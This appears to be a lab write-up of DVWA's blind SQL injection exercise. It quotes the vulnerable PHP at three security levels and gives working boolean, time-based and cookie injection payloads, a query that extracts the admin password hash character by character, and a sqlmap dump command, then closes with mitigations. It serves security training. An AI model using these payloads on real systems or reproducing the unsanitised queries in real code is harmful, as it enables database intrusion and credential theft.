# DVWA - Blind SQL Injection

## Description

**Vulnerability:** Blind SQL Injection (boolean- and time-based)
**Impact:** The query is injectable but results are not printed — the page only reveals **"User ID exists"** vs **"User ID is MISSING"** (and HTTP 200 vs 404). An attacker infers data one bit at a time by asking true/false questions, or by timing the server's response.

Full vulnerable source for each level is in [`./source/`](./source/).

The screenshots show a **TRUE** condition returning *"User ID exists in the database."* — the oracle an attacker exploits.

---

## LOW Security Level

Same unsanitised concatenation as classic SQLi, but only a boolean is leaked ([`source/low.php`](./source/low.php)):

```php
$id = $_GET[ 'id' ];
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
$exists = (mysqli_num_rows( $result ) > 0);   // only this true/false is shown
```

**Boolean-based** — compare the two responses:

```
1' AND 1=1 -- -      ->  "User ID exists"   (TRUE)
1' AND 1=2 -- -      ->  "User ID is MISSING" (FALSE)
```

![Boolean TRUE condition at low level](./screenshots/low.png)

**Data extraction** — swap the condition for a question about the data, e.g. test the first character of the admin password hash:

```
1' AND SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)='8' -- -
```

**Time-based** (when no boolean differs) — infer TRUE by a deliberate delay:

```
1' AND SLEEP(3) -- -
```

Automate with `sqlmap`:

```
sqlmap -u "http://127.0.0.1:4280/vulnerabilities/sqli_blind/?id=1&Submit=Submit" \
       --cookie="PHPSESSID=<sess>; security=low" --technique=B --dump -T users
```

---

## MEDIUM Security Level

Input is escaped with `mysqli_real_escape_string` and submitted via POST drop-down, but the value is **unquoted** → numeric injection ([`source/medium.php`](./source/medium.php)):

```php
$id = mysqli_real_escape_string( ..., $_POST['id'] );
$query = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
```

Escaping quotes is irrelevant with no quotes to escape. Submit via an intercepting proxy / modified request:

```
1 AND 1=1        ->  exists
1 AND 1=2        ->  missing
```

![Boolean TRUE condition at medium level (numeric injection)](./screenshots/medium.png)

---

## HIGH Security Level

The `id` is read from a **cookie** instead of the request body, and a random `sleep` is sprinkled in to add noise to timing attacks ([`source/high.php`](./source/high.php)):

```php
$id = $_COOKIE[ 'id' ];
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
```

Still concatenated unsanitised — just inject through the `id` cookie instead of a parameter:

```
Cookie: id=1' AND 1=1 -- -      ->  exists
Cookie: id=1' AND 1=2 -- -      ->  missing
```

`LIMIT 1` is neutralised by the trailing comment. The random delay slightly degrades time-based inference but boolean extraction still works. (No screenshot captured for this level — set the `id` cookie with a proxy or `curl --cookie "id=1' AND 1=1 -- -; security=high"` to reproduce.)

---

## Mitigation

- **Prepared statements** everywhere — the fix is identical to classic SQLi.
- Return generic responses and avoid leaking existence via status codes; add real rate-limiting so bit-by-bit extraction is impractical.

## Resources

- https://owasp.org/www-community/attacks/Blind_SQL_Injection
- https://portswigger.net/web-security/sql-injection/blind
- https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
